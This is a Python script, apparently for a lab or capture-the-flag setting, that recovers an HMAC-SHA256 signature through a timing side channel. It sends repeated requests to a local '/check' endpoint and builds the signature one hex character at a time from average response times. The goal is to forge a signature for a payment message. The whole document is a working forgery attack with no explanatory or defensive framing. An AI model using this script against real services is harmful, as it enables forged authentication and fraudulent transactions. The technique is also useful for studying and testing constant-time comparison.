import requests, statistics, string, time

BASE = "http://127.0.0.1:5000/check"
MSG = "pay:100->alice"
HEX = "0123456789abcdef"

def try_sig(prefix: str, trials: int = 4):
    # return average response time for a candidate prefix
    sig = prefix + "0" * (64 - len(prefix))
    t = []
    for _ in range(trials):
        start = time.perf_counter()
        r = requests.get(BASE, params={"msg": MSG, "sig": sig})
        t.append(time.perf_counter() - start)
    return statistics.mean(t)

def recover():
    found = ""
    for i in range(64):  # sha256 hex len
        best_ch = None
        best_t = -1.0
        for ch in HEX:
            avg = try_sig(found + ch)
            if avg > best_t:
                best_t, best_ch = avg, ch
        found += best_ch
        print(f"[{i+1:02d}/64] {found}")
    return found

if __name__ == "__main__":
    print("Recovering HMAC via timing...")
    sig = recover()
    print("Recovered:", sig)
